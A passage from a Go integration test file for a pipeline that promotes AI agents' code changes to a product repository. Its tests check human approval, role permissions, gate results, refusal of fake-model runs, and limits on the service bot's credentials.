//go:build promotion

// The way from the branch of a run to the product, on two real Forgejos with the branch
// rules of dev/seed, a Postgres and a MinIO. Run them with `make
// promotion-test`, which starts throwaway ones.
//
// The runs here are written into the throwaway database as runs with a real
// model. No setting of the services does that: a run of the fake model is
// refused everywhere, also here.
package promotion

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"connectrpc.com/connect"
	"github.com/aws/aws-sdk-go-v2/aws"
	"github.com/aws/aws-sdk-go-v2/credentials"
	"github.com/aws/aws-sdk-go-v2/service/s3"
	"github.com/google/uuid"
	"github.com/jackc/pgx/v5/pgxpool"
	"github.com/stretchr/testify/require"

	"tada/internal/auth"
	"tada/internal/backlog"
	"tada/internal/definition"
	"tada/internal/gates"
	"tada/internal/gates/rule"
	"tada/internal/gen/db"
	tadav1 "tada/internal/gen/proto/tada/v1"
	"tada/internal/gen/proto/tada/v1/tadav1connect"
	"tada/internal/gitclone"
	"tada/internal/pg"
	"tada/internal/producthost/forgejo"
	"tada/internal/producthost/github"
	"tada/internal/producthost/rest"
	"tada/internal/runcreds"
)

const (
	org    = "acme"
	admin  = "tada-admin" // stands for a person
	bot    = "tada-bot"
	bucket = "artifacts"
)

type object = map[string]any

func env(t *testing.T, name string) string {
	t.Helper()
	value := os.Getenv(name)
	require.NotEmpty(t, value, "%s is not set: run this with `make promotion-test`", name)
	return value
}

func storage(t *testing.T, service string) *s3.Client {
	return s3.New(s3.Options{
		BaseEndpoint: aws.String(env(t, "S3_ENDPOINT")), Region: "us-east-1", UsePathStyle: true,
		Credentials: credentials.NewStaticCredentialsProvider(service, service+"-minio", ""),
	})
}

// host is the API of one Forgejo for one user.
type host struct{ url, user, token string }

func (h host) call(ctx context.Context, method, path string, body, answer any) error {
	data, err := json.Marshal(body)
	if err != nil {
		return err
	}
	req, err := http.NewRequestWithContext(ctx, method, h.url+"/api/v1"+path, bytes.NewReader(data))
	if err != nil {
		return err
	}
	req.Header.Set("Authorization", "token "+h.token)
	req.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return err
	}
	defer func() { _ = resp.Body.Close() }()
	text, err := io.ReadAll(resp.Body)
	if err != nil {
		return err
	}
	if resp.StatusCode >= 400 {
		return fmt.Errorf("%s %s: %d: %s", method, path, resp.StatusCode, text)
	}
	if answer == nil {
		return nil
	}
	return json.Unmarshal(text, answer)
}

func (h host) must(t *testing.T, method, path string, body, answer any) {
	t.Helper()
	require.NoError(t, h.call(t.Context(), method, path, body, answer))
}

func (h host) git(name string) string {
	return strings.Replace(h.url, "://", "://"+h.user+":"+h.token+"@", 1) + "/" + org + "/" + name + ".git"
}

func git(t *testing.T, dir string, args ...string) string {
	t.Helper()
	out, err := tryGit(dir, args...)
	require.NoError(t, err, "git %v: %s", args, out)
	return out
}

func tryGit(dir string, args ...string) (string, error) {
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	cmd.Env = []string{
		"PATH=" + os.Getenv("PATH"), "HOME=/nonexistent", "GIT_CONFIG_GLOBAL=/dev/null", "GIT_CONFIG_NOSYSTEM=1", "GIT_TERMINAL_PROMPT=0",
		"GIT_AUTHOR_NAME=x", "GIT_AUTHOR_EMAIL=x@example.com", "GIT_COMMITTER_NAME=x", "GIT_COMMITTER_EMAIL=x@example.com",
	}
	out, err := cmd.CombinedOutput()
	return strings.TrimSpace(string(out)), err
}

// lines are far enough apart to be changed without a conflict.
const lines = "one\n2\n3\n4\n5\n6\nseven\n8\n9\n10\n11\n12\nthirteen\n"

type files map[string]string

var repositories atomic.Int64

// world is a repository in Forgejo and on the product, with the two services.
type world struct {
	name, path   string
	id           uuid.UUID
	dir          string // clone of a person
	staging      host   // tada-bot
	person       host   // at the product
	productBot   host
	clone        *gitclone.Clone // of Forgejo, as the worker has it
	fixtures     *pgxpool.Pool   // with all rights
	keeper       *Keeper
	api          string
	approver     tadav1connect.ChangeServiceClient
	startedBy    uuid.UUID
	personBranch int
	criteria     *Criteria // of the next change
}

func newWorld(t *testing.T) *world {
	ctx := t.Context()
	name := fmt.Sprintf("promotion-%d", repositories.Add(1))
	w := &world{
		name: name, path: "/repos/" + org + "/" + name, id: uuid.New(), dir: t.TempDir(),
		staging:    host{env(t, "FORGEJO_URL"), bot, env(t, "FORGEJO_BOT_TOKEN")},
		person:     host{env(t, "GITHUB_STANDIN_URL"), admin, env(t, "GITHUB_STANDIN_ADMIN_TOKEN")},
		productBot: host{env(t, "GITHUB_STANDIN_URL"), bot, env(t, "GITHUB_STANDIN_BOT_TOKEN")},
	}
	stagingAdmin := host{w.staging.url, admin, env(t, "FORGEJO_ADMIN_TOKEN")}
	git(t, w.dir, "init", "--quiet", "--initial-branch=main")
	git(t, w.dir, "remote", "add", "origin", w.person.git(name))
	w.write(t, "first", files{"prices.txt": lines, "notes.txt": "first\n"})
	for _, h := range []host{w.person, stagingAdmin} {
		h.must(t, "POST", "/orgs/"+org+"/repos", object{"name": name, "private": true, "default_branch": "main"}, nil)
		if h == w.person {
			git(t, w.dir, "push", "--quiet", "origin", "main")
			// Forgejo notices the first push a moment later. Until then the repository is
			// empty and has no pull requests: status 404.
			require.Eventually(t, func() bool {
				now := struct{ Empty bool }{true}
				err := h.call(t.Context(), "GET", w.path, nil, &now)
				return err == nil && !now.Empty
			}, 30*time.Second, 50*time.Millisecond, "the stand-in for GitHub does not notice the first push")
		}
		var rules []object
		h.must(t, "GET", "/repos/"+org+"/go-stockroom/branch_protections", nil, &rules)
		require.NotEmpty(t, rules)
		for _, rule := range rules {
			h.must(t, "POST", w.path+"/branch_protections", rule, nil)
		}
	}

	pool := func(variable string) *pgxpool.Pool {
		p, err := pgxpool.New(ctx, env(t, variable))
		require.NoError(t, err)
		t.Cleanup(p.Close)
		return p
	}
	w.fixtures = pool("ADMIN_DATABASE_URL")
	services := pool("DATABASE_URL")
	w.keeper = &Keeper{
		Name: "github", Pool: services, Forgejo: w.staging.url, Token: w.staging.token, Dir: t.TempDir(),
		Host: forgejo.StandIn(w.productBot.url+"/api/v1", w.productBot.url, w.productBot.token),
	}
	w.exec(t, `INSERT INTO repositories (id, staging_name, product_name, data_level, data_level_set_by, data_level_set_at, data_level_reason)
		VALUES ($1, $2, $2, 'eu', 'test', now(), 'test')`, w.id, org+"/"+name)

	w.serve(t, services)
	w.approver = w.as(t, "approver")
	require.NoError(t, w.fixtures.QueryRow(ctx, `INSERT INTO people (issuer, subject, login) VALUES ('test', $1, 'starter') RETURNING id`, name).Scan(&w.startedBy))

	var err error
	w.clone, err = gitclone.Open(ctx, filepath.Join(t.TempDir(), "clone"), w.keeper.staging(w.row(), "main"))
	require.NoError(t, err)
	w.round(t) // makes main on Forgejo
	return w
}

// serve is what cmd/api does, with the development login.
func (w *world) serve(t *testing.T, pool *pgxpool.Pool) {
	login, err := auth.NewMethod(func(name string) string { return map[string]string{"AUTH": "dev", "ENVIRONMENT": "dev"}[name] })
	require.NoError(t, err)
	sessions := &auth.Sessions{Pool: pool, Issuer: login.Issuer()}
	options := connect.WithInterceptors(sessions.Check())
	mux := http.NewServeMux()
	mux.Handle(login.Handler(sessions, options))
	mux.Handle(tadav1connect.NewChangeServiceHandler(API{Pool: pool, Objects: Objects{Client: storage(t, "api"), Bucket: bucket}}, options))
	server := httptest.NewServer(mux)
	t.Cleanup(server.Close)
	w.api = server.URL
}

// as returns a client for the person with a role.
func (w *world) as(t *testing.T, role string) tadav1connect.ChangeServiceClient {
	answer, err := tadav1connect.NewDevLoginServiceClient(http.DefaultClient, w.api).DevLogin(t.Context(), connect.NewRequest(&tadav1.DevLoginRequest{User: role}))
	require.NoError(t, err)
	return tadav1connect.NewChangeServiceClient(http.DefaultClient, w.api, connect.WithInterceptors(connect.UnaryInterceptorFunc(
		func(next connect.UnaryFunc) connect.UnaryFunc {
			return func(ctx context.Context, req connect.AnyRequest) (connect.AnyResponse, error) {
				req.Header().Set("Authorization", "Bearer "+answer.Msg.SessionToken)
				return next(ctx, req)
			}
		})))
}

func (w *world) exec(t *testing.T, sql string, args ...any) {
	t.Helper()
	_, err := w.fixtures.Exec(t.Context(), sql, args...)
	require.NoError(t, err)
}

func (w *world) text(t *testing.T, sql string, args ...any) string {
	t.Helper()
	var value string
	require.NoError(t, w.fixtures.QueryRow(t.Context(), sql, args...).Scan(&value))
	return value
}

func (w *world) write(t *testing.T, message string, change files) string {
	t.Helper()
	for name, content := range change {
		require.NoError(t, os.WriteFile(filepath.Join(w.dir, name), []byte(content), 0o600))
	}
	git(t, w.dir, "add", "--all")
	git(t, w.dir, "commit", "--quiet", "--message", message)
	return git(t, w.dir, "rev-parse", "HEAD")
}

type change struct {
	run          uuid.UUID
	Commit, Tree string
}

// origin says who did the work of a run.
type origin struct{ mode, provider, executor string }

var realModel = origin{"live", "mistral", "codex"}

// deliver pushes the branch of a run, which begins at main on Forgejo, and writes
// the rows that a finished run leaves behind.
func (w *world) deliver(t *testing.T, from origin, content files) change {
	t.Helper()
	run := uuid.Must(uuid.NewV7()) // as real ones, whose order is that of their start
	base := w.checkoutCopy(t)
	w.exec(t, `INSERT INTO work_items (id, repository_id, type, state, title, body, created_by, source_url)
		VALUES ($1, $2, 'bug_fix', 'in_progress', 'A wrong total', 'b', $3, 'https://github.com/acme/x/issues/1')`, run, w.id, w.startedBy)
	w.exec(t, `INSERT INTO runs (id, work_item_id, status, title, body, base_commit, cost_limit_microeuro, started_by, ended_at, staging_commit, staging_tree)
		VALUES ($1, $1, 'running', 'A wrong total', 'b', $2, 1000000, $3, NULL, NULL, NULL)`, run, base, w.startedBy)
	return w.finish(t, run, run, base, from, content)
}

// finish commits the work of a run in the clone, pushes its branch, and writes the
// rows that a finished run leaves behind.
func (w *world) finish(t *testing.T, run, item uuid.UUID, base string, from origin, content files) change {
	t.Helper()
	ctx := t.Context()
	c := change{run, w.write(t, "work of an agent", content), ""}
	c.Tree = git(t, w.dir, "rev-parse", "HEAD^{tree}")
	git(t, w.dir, "push", "--quiet", w.staging.git(w.name), "HEAD:refs/heads/"+runcreds.Branch(run))
	_, err := w.clone.Fetch(ctx, w.keeper.staging(w.row(), runcreds.Branch(run)), "refs/test/run")
	require.NoError(t, err)

	code, checked := uuid.New(), uuid.New()
	w.exec(t, `UPDATE runs SET status = 'succeeded', base_commit = $2, ended_at = now(), staging_commit = $3, staging_tree = $4 WHERE id = $1`, run, base, c.Commit, c.Tree)
	w.exec(t, `INSERT INTO steps (id, run_id, name, status, ended_at) VALUES ($1, $3, 'code', 'succeeded', now()), ($2, $3, 'gates', 'succeeded', now())`, code, checked, run)
	if from != (origin{}) {
		w.exec(t, `INSERT INTO run_manifests (step_id, tada_version, executor, executor_version, model, gateway_mode, data_level, image_digest, environment_sha256, prompt_sha256)
			VALUES ($1, 'v', $2, 'v', 'm', $3, 'eu', 'd', repeat('a', 64), repeat('a', 64))`, code, from.executor, from.mode)
		w.exec(t, `INSERT INTO model_calls (step_id, provider, endpoint, model, status, ended_at, cost_microeuro) VALUES ($1, $2, 'e', 'm', 'succeeded', now(), 250000)`, code, from.provider)
	}
	evidence, err := Describe(ctx, w.clone, base, c.Commit, "The total is right.\nBefore: 3\nAfter: 4")
	require.NoError(t, err)
	evidence.Note = &backlog.ClosingNote{Step: code, Done: "Rounds once", Decided: "Late, for the cents", NotChecked: "Other currencies"}
	w.exec(t, `INSERT INTO run_notes (step_id, run_id, item_id, done, decided, not_checked) VALUES ($1, $2, $3, 'Rounds once', 'Late, for the cents', 'Other currencies')`, code, run, item)
	notes, err := NewNotesWith(c.Tree, nil, evidence.Note, noHits)
	require.NoError(t, err)
	kept, err := notes.Store()
	require.NoError(t, err)
	w.exec(t, `UPDATE runs SET notes = $2 WHERE id = $1`, run, kept)
	evidence.Criteria = w.criteria
	require.NoError(t, evidence.Store(ctx, db.New(w.fixtures), storage(t, "orchestrator-worker"), bucket, run, checked))
	for _, gate := range gates.All {
		w.exec(t, `INSERT INTO gate_results (step_id, gate, tree_hash, outcome, summary, not_checked, evidence_artifact_id)
			SELECT $1, $2, $3, 'passed', 'ok', '{"the speed"}', id FROM artifacts WHERE step_id = $1`, checked, string(gate), c.Tree)
	}
	return c
}

// checkoutCopy checks out main on Forgejo and returns its commit.
func (w *world) checkoutCopy(t *testing.T) string {
	t.Helper()
	git(t, w.dir, "fetch", "--quiet", w.staging.git(w.name), "main")
	git(t, w.dir, "checkout", "--quiet", "--detach", "FETCH_HEAD")
	return git(t, w.dir, "rev-parse", "HEAD")
}

// noteForAgents is what other agents could read of the closing note of a change.
func (w *world) noteForAgents(t *testing.T, c change) string {
	t.Helper()
	return w.text(t, `SELECT final_summary FROM agent_items WHERE id = $1`, c.run)
}

func (w *world) approve(t *testing.T, c change) {
	t.Helper()
	_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree}))
	require.NoError(t, err)
}

func (w *world) round(t *testing.T) {
	t.Helper()
	require.NoError(t, w.tryRound(t))
}

// tryRound does what the service does each minute, for this repository only.
func (w *world) tryRound(t *testing.T) error {
	return w.keeper.repository(t.Context(), w.row())
}

func (w *world) row() db.ListRepositoriesRow {
	return db.ListRepositoriesRow{ID: pg.UUID(w.id), StagingName: org + "/" + w.name, ProductName: org + "/" + w.name}
}

// commit puts a change of a person on the product, through a pull request.
func (w *world) commit(t *testing.T, content files) {
	t.Helper()
	w.personBranch++
	branch := fmt.Sprintf("person/%d", w.personBranch)
	git(t, w.dir, "fetch", "--quiet", "origin", "main")
	git(t, w.dir, "checkout", "--quiet", "--detach", "FETCH_HEAD")
	w.write(t, "a person's commit", content)
	git(t, w.dir, "push", "--quiet", "origin", "HEAD:refs/heads/"+branch)
	var pull rest.Pull
	require.Eventually(t, func() bool {
		return w.productBot.call(t.Context(), "POST", w.path+"/pulls", object{"head": branch, "base": "main", "title": branch}, &pull) == nil
	}, 20*time.Second, 200*time.Millisecond)
	w.merge(t, pull.Number)
	git(t, w.dir, "push", "--quiet", "origin", ":refs/heads/"+branch)
}

func (w *world) merge(t *testing.T, number int32) {
	t.Helper()
	path := fmt.Sprintf("%s/pulls/%d", w.path, number)
	w.person.must(t, "POST", path+"/reviews", object{"event": "APPROVED", "body": "ok"}, nil)
	require.Eventually(t, func() bool {
		return w.person.call(t.Context(), "POST", path+"/merge", object{"Do": "squash"}, nil) == nil
	}, 20*time.Second, 200*time.Millisecond)
}

// number of the item of a change.
func (w *world) itemNumber(t *testing.T, c change) string {
	t.Helper()
	return w.text(t, `SELECT number FROM work_items WHERE id = $1`, c.run)
}

func (w *world) branch(t *testing.T, c change) string {
	t.Helper()
	return Branch(c.run, w.itemNumber(t, c))
}

// branches of tada on the product.
func (w *world) branches(t *testing.T) string {
	t.Helper()
	return git(t, w.dir, "ls-remote", w.productBot.git(w.name), "refs/heads/tada/*")
}

// pulls are all pull requests but those of commit. A pull request whose branch
// is gone has another name for it, so the title decides.
func (w *world) pulls(t *testing.T) []rest.Pull {
	t.Helper()
	var all []struct {
		rest.Pull
		Title string `json:"title"`
	}
	w.productBot.must(t, "GET", w.path+"/pulls?state=all", nil, &all)
	var others []rest.Pull
	for _, pull := range all {
		if !strings.HasPrefix(pull.Title, "person/") {
			others = append(others, pull.Pull)
		}
	}
	return others
}

// states of the run's promotion and its work item.
func (w *world) states(t *testing.T, c change) (promotion, item string) {
	t.Helper()
	return w.text(t, `SELECT coalesce((SELECT status FROM promotions WHERE run_id = $1 ORDER BY created_at DESC LIMIT 1), '')`, c.run),
		w.text(t, `SELECT state FROM work_items WHERE id = $1`, c.run)
}

func (w *world) requireStates(t *testing.T, c change, promotion, item string) {
	t.Helper()
	gotPromotion, gotItem := w.states(t, c)
	require.Equal(t, []string{promotion, item}, []string{gotPromotion, gotItem})
}

func (w *world) events(t *testing.T, c change) string {
	t.Helper()
	return w.text(t, `SELECT coalesce(string_agg(type, ' ' ORDER BY id), '') FROM events WHERE run_id = $1`, c.run)
}

// waiting are the changes that can still get a pull request.
func (w *world) waiting(t *testing.T) []string {
	t.Helper()
	runs, err := db.New(w.fixtures).ListWaitingChanges(t.Context(), pg.UUID(w.id))
	require.NoError(t, err)
	ids := []string{}
	for _, run := range runs {
		ids = append(ids, uuid.UUID(run.Bytes).String())
	}
	return ids
}

// reject says no to a change, whatever became of it.
func (w *world) reject(t *testing.T, c change) {
	t.Helper()
	_, err := w.approver.RejectChange(t.Context(), connect.NewRequest(&tadav1.RejectChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: "a mistake"}))
	require.NoError(t, err)
}

// TestReviewThatDidNotPass: nobody can approve a change without knowing that its
// reviewer found a fault, or that none has looked.
func TestReviewThatDidNotPass(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"prices.txt": strings.Replace(lines, "one", "ONE", 1)})
	for review, problem := range map[string]string{"none": "No reviewer has looked", "blocked": "findings that block", "passed": ""} {
		w.exec(t, "UPDATE runs SET review = $2 WHERE id = $1", c.run, review)
		seen, err := w.approver.GetChange(t.Context(), connect.NewRequest(&tadav1.GetChangeRequest{RunId: c.run.String()}))
		require.NoError(t, err)
		if problem == "" {
			require.Empty(t, seen.Msg.Problems)
			continue
		}
		require.Len(t, seen.Msg.Problems, 1)
		require.Contains(t, seen.Msg.Problems[0], problem)
		_, err = w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree}))
		require.Equal(t, connect.CodeFailedPrecondition, connect.CodeOf(err))
	}
}

// TestPromotion is the whole way, with every decision that a person makes.
func TestPromotion(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"prices.txt": strings.Replace(lines, "one", "ONE", 1)})
	w.exec(t, `UPDATE work_items SET public = true WHERE id = $1`, c.run) // everybody can read the product
	w.round(t)
	require.Empty(t, w.branches(t), "nothing on the product before the approval")

	shown, err := w.approver.GetChange(t.Context(), connect.NewRequest(&tadav1.GetChangeRequest{RunId: c.run.String()}))
	require.NoError(t, err)
	seen := shown.Msg
	require.Empty(t, seen.Problems)
	require.Equal(t, c.Tree, seen.Tree)
	require.Contains(t, seen.Diff, "-one\n+ONE")
	require.Len(t, seen.Files, 1)
	require.EqualValues(t, 250000, seen.CostMicroeuro)
	require.Len(t, seen.Gates, len(gates.All))
	require.Equal(t, []string{"the speed"}, seen.Gates[0].NotChecked)
	require.Contains(t, seen.Explanation, "Before: 3\nAfter: 4")
	require.Equal(t, []string{"Rounds once", "Late, for the cents", "Other currencies"}, []string{seen.ClosingNote.Done, seen.ClosingNote.Decided, seen.ClosingNote.NotChecked})
	require.Empty(t, w.noteForAgents(t, c), "nobody has approved it")
	// Changed behind the back of the approver, who sees the text from above.
	w.exec(t, `UPDATE run_notes SET done = 'evil' WHERE run_id = $1`, c.run)
	require.Nil(t, seen.Decision)

	approve := func(who tadav1connect.ChangeServiceClient, tree string) error {
		_, err := who.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: tree}))
		return err
	}
	for _, role := range []string{"viewer", "operator"} {
		require.Equal(t, connect.CodePermissionDenied, connect.CodeOf(approve(w.as(t, role), c.Tree)), role)
		_, err := w.as(t, role).RejectChange(t.Context(), connect.NewRequest(&tadav1.RejectChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: "no"}))
		require.Equal(t, connect.CodePermissionDenied, connect.CodeOf(err), role)
	}
	stranger := tadav1connect.NewChangeServiceClient(http.DefaultClient, w.api)
	require.Equal(t, connect.CodeUnauthenticated, connect.CodeOf(approve(stranger, c.Tree)))
	require.ErrorContains(t, approve(w.approver, strings.Repeat("a", 40)), "not the one that you name")
	w.round(t)
	require.Empty(t, w.branches(t), "a refused approval changes nothing")

	require.NoError(t, approve(w.approver, c.Tree))
	require.ErrorContains(t, approve(w.approver, c.Tree), "decided")
	require.Empty(t, w.noteForAgents(t, c), "the approval is for another text")
	w.exec(t, `UPDATE run_notes SET done = 'Rounds once' WHERE run_id = $1`, c.run)
	require.Regexp(t, `^\[tada: [^]]*\]\n\nDone: Rounds once\n\nDecided, and why: Late, for the cents\n\nNot checked: Other currencies$`, w.noteForAgents(t, c))
	w.round(t)
	w.requireStates(t, c, "open", "in_progress")
	pulls := w.pulls(t)
	require.Len(t, pulls, 1)
	require.Equal(t, "open", pulls[0].State)
	require.Equal(t, seen.PullRequestBody, pulls[0].Body, "the approver saw this text")
	git(t, w.dir, "fetch", "--quiet", "origin", "refs/heads/"+w.branch(t, c))
	require.Equal(t, c.Tree, git(t, w.dir, "rev-parse", "FETCH_HEAD^{tree}"), "exactly the approved tree")
	// People find the item in all three (ADR-0038).
	require.Equal(t, "Change of tada run "+c.run.String()+" for "+w.itemNumber(t, c), git(t, w.dir, "log", "-1", "--format=%B", "FETCH_HEAD"))
	require.Equal(t, "tada/"+w.itemNumber(t, c)+"-"+c.run.String(), pulls[0].Head.Ref)
	require.Contains(t, pulls[0].Body, "| Item | "+w.itemNumber(t, c)+" |")
	require.Equal(t, "tada: A wrong total ("+w.itemNumber(t, c)+")", seen.PullRequestTitle)
	require.Equal(t, git(t, w.dir, "ls-remote", "origin", "refs/heads/main")[:40], git(t, w.dir, "rev-parse", "FETCH_HEAD^"), "one commit on main")

	// The credential of the service can neither merge nor push to main, nor
	// change the rules.
	merge := fmt.Sprintf("%s/pulls/%d/merge", w.path, pulls[0].Number)
	require.Error(t, w.productBot.call(t.Context(), "POST", merge, object{"Do": "squash"}, nil))
	require.Error(t, w.productBot.call(t.Context(), "POST", merge, object{"Do": "squash", "force_merge": true}, nil))
	_, err = tryGit(w.dir, "push", "--quiet", w.productBot.git(w.name), "FETCH_HEAD:refs/heads/main")
	require.Error(t, err)
	require.Error(t, w.productBot.call(t.Context(), "DELETE", w.path+"/branch_protections/main", nil, nil))

	w.round(t)
	require.Len(t, w.pulls(t), 1, "another round opens no second one")
	w.merge(t, pulls[0].Number)
	w.round(t)
	w.requireStates(t, c, "merged", "done")
	require.Equal(t, git(t, w.dir, "ls-remote", "origin", "refs/heads/main")[:40],
		w.text(t, `SELECT merge_commits[1] FROM promotions WHERE run_id = $1`, c.run))
	require.Empty(t, w.waiting(t))
	require.Equal(t, "change.approved promotion.opened promotion.merged", w.events(t, c))
	w.round(t)
	w.requireStates(t, c, "merged", "done")
}

// TestOnlyWorkOfAModel refuses a run in which no model did the work, before the
// approval and, if somebody writes an approval into the database, after it.
func TestOnlyWorkOfAModel(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	for name, from := range map[string]origin{
		"fake model":           {"fake", "fake", "codex"},
		"replay":               {"replay", "replay", "codex"},
		"fake agent":           {"live", "mistral", "fake:good"},
		"no calls":             {},
		"fake call among real": {"live", "fake", "codex"},
	} {
		c := w.deliver(t, from, files{"notes.txt": name + "\n"})
		_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree}))
		require.Equal(t, connect.CodeFailedPrecondition, connect.CodeOf(err), name)
		require.ErrorContains(t, err, "model", name)

		w.exec(t, `INSERT INTO approvals (run_id, tree_hash, decision, is_exception, decided_by) VALUES ($1, $2, 'approved', false, $3)`, c.run, c.Tree, w.startedBy)
		require.ErrorContains(t, w.tryRound(t), "is not promoted", name)
		require.Empty(t, w.branches(t), name)
		// Make place for the next one.
		w.exec(t, `UPDATE runs SET withdrawn_at = now(), withdrawn_reason = 'test' WHERE id = $1`, c.run)
		w.round(t)
	}
}

// TestIncompleteEvidence refuses what a person could not judge.
func TestIncompleteEvidence(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	refused := func(why string) {
		t.Helper()
		_, err := w.approver.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree}))
		require.Equal(t, connect.CodeFailedPrecondition, connect.CodeOf(err))
		require.ErrorContains(t, err, why)
	}
	w.exec(t, `UPDATE gate_results SET outcome = 'error' WHERE step_id IN (SELECT id FROM steps WHERE run_id = $1) AND gate = 'tests'`, c.run)
	refused("The gate tests has not passed")
	// A test in quarantine does not stop the change, and nobody can overlook it.
	w.exec(t, `UPDATE gate_results SET outcome = 'quarantined' WHERE step_id IN (SELECT id FROM steps WHERE run_id = $1) AND gate = 'tests'`, c.run)
	seen, err := w.approver.GetChange(t.Context(), connect.NewRequest(&tadav1.GetChangeRequest{RunId: c.run.String()}))
	require.NoError(t, err)
	require.Empty(t, seen.Msg.Problems)
	require.True(t, slices.ContainsFunc(seen.Msg.Gates, func(g *tadav1.GateResult) bool { return g.Gate == "tests" && g.Outcome == "quarantined" }))
	require.Contains(t, seen.Msg.PullRequestBody, "unstable failed | `tests` |")
	w.exec(t, `UPDATE gate_results SET outcome = 'passed' WHERE step_id IN (SELECT id FROM steps WHERE run_id = $1)`, c.run)
	w.exec(t, `UPDATE artifacts SET type = 'change_cut' WHERE type = 'change' AND step_id IN (SELECT id FROM steps WHERE run_id = $1)`, c.run)
	refused("which files a person does not see")
	w.exec(t, `UPDATE artifacts SET type = 'other' WHERE type = 'change_cut' AND step_id IN (SELECT id FROM steps WHERE run_id = $1)`, c.run)
	refused("not stored")
}

// TestWhatApplied: a change of the pipeline work goes to the product by what it
// had to show, and by nothing less.
func TestWhatApplied(t *testing.T) {
	t.Parallel()
	w := newWorld(t)
	c := w.deliver(t, realModel, files{"notes.txt": "second\n"})
	// A refactoring: no failing test, and no other test than before.
	w.exec(t, `DELETE FROM gate_results WHERE gate = 'reproduction' AND step_id IN (SELECT id FROM steps WHERE run_id = $1)`, c.run)
	applied := slices.DeleteFunc(slices.Clone(gates.All), func(g gates.Gate) bool { return g == gates.Reproduction })
	store := func(review string, names ...gates.Gate) {
		r := &Requirements{Tree: c.Tree, Reviewer: true, Doubted: []int{2}, NotApplied: []SkippedGate{{Gate: "reproduction", When: "x", Why: "The item is a refactoring."}}}
		for _, name := range names {
			r.Gates = append(r.Gates, RequiredGate{string(name), string(name)})
		}
		data, err := r.Store()
		require.NoError(t, err)
		w.exec(t, "UPDATE runs SET work_type = 'refactoring', review = $2, requirements = $3 WHERE id = $1", c.run, review, data)
	}
	see := func() *tadav1.GetChangeResponse {
		seen, err := w.approver.GetChange(t.Context(), connect.NewRequest(&tadav1.GetChangeRequest{RunId: c.run.String()}))
		require.NoError(t, err)
		return seen.Msg
	}
	approve := func(who tadav1connect.ChangeServiceClient, reason string, named ...string) error {
		_, err := who.ApproveChange(t.Context(), connect.NewRequest(&tadav1.ApproveChangeRequest{RunId: c.run.String(), Tree: c.Tree, Reason: reason, InSpiteOf: named}))
		return err
	}
	require.ErrorContains(t, approve(w.approver, ""), "reproduction has not passed", "without the record, the fixed list counts")

	store("passed", applied...)
	require.Empty(t, see().Problems)
	require.Equal(t, "reproduction", see().NotApplied[0].Gate)
	store("passed", append(slices.Clone(applied), gates.UnchangedTests)...)
	require.ErrorContains(t, approve(w.approver, "why", "unchanged_tests"), "unchanged_tests has not passed", "it applied and has no result")
	store("passed", slices.DeleteFunc(slices.Clone(applied), func(g gates.Gate) bool { return g == gates.Secrets })...)
	require.ErrorContains(t, approve(w.approver, "why"), "check secrets was not part of this run")
	store("passed", applied...)
	w.exec(t, "UPDATE runs SET work_type = 'bug_fix' WHERE id = $1", c.run)
	require.ErrorContains(t, approve(w.approver, "why"), "check reproduction was not part of this run")

	// Its tier asks for two reviews and there is one, so nobody can approve it by
	// accident. A tier that says less takes nothing away.
	tier := func(tree string, of definition.Tier) {
		data, err := (&Tier{Tree: tree, Tier: gates.Tier{Tier: of, Rules: []gates.TierRule{{Name: "packages", When: "change.packages > 0"}}, Why: "Changed files: 1.", AnotherReview: true}}).Store()
		require.NoError(t, err)
		w.exec(t, "UPDATE runs SET tier = $2 WHERE id = $1", c.run, data)
	}
	store("passed", applied...)
	require.Nil(t, see().Tier, "a run from before there were tiers")
	w.exec(t, `UPDATE runs SET requirements = requirements || '{"reviews": 2, "reviewed": 1}' WHERE id = $1`, c.run)
	tier(c.Tree, definition.HighTier)
	seen := see()
	require.Equal(t, []string{"high", "packages", "change.packages > 0"}, []string{seen.Tier.GetTier(), seen.Tier.Rules[0].Name, seen.Tier.Rules[0].When})
	require.Contains(t, seen.PullRequestBody, "**Risk tier: high.** Set by the rule `packages`")
	require.Equal(t, []string{"passed", inSpiteOfNoSecond}, []string{seen.Review.Result, seen.Review.InSpiteOf})
	require.ErrorContains(t, approve(w.approver, ""), "the second review that its risk tier asks for is missing")
	open, err := OutcomeAPI{Pool: w.fixtures}.GetOutcomes(t.Context(), connect.NewRequest(&tadav1.GetOutcomesRequest{Repository: w.row().StagingName}))
	require.NoError(t, err)
	require.Len(t, open.Msg.OpenGates, 1)
	require.Equal(t, inSpiteOfNoSecond, open.Msg.OpenGates[0].Gate)
	tier(strings.Repeat("b", 40), definition.LowTier)
	require.Nil(t, see().Tier, "the tier of another tree is not shown")
	require.ErrorContains(t, approve(w.approver, "why", inSpiteOfNoSecond), "risk tier of another tree")
	store("none", slices.DeleteFunc(slices.Clone(applied), func(g gates.Gate) bool { return g == gates.Secrets })...)
	tier(c.Tree, definition.DocsTestOnlyTier)
	require.ErrorContains(t, approve(w.approver, "why", inSpiteOfNoReview), "check secrets was not part of this run")
	tier(c.Tree, definition.HighTier)

	store("none", applied...)
	require.Equal(t, []string{"none", inSpiteOfNoReview}, []string{see().Review.Result, see().Review.InSpiteOf})
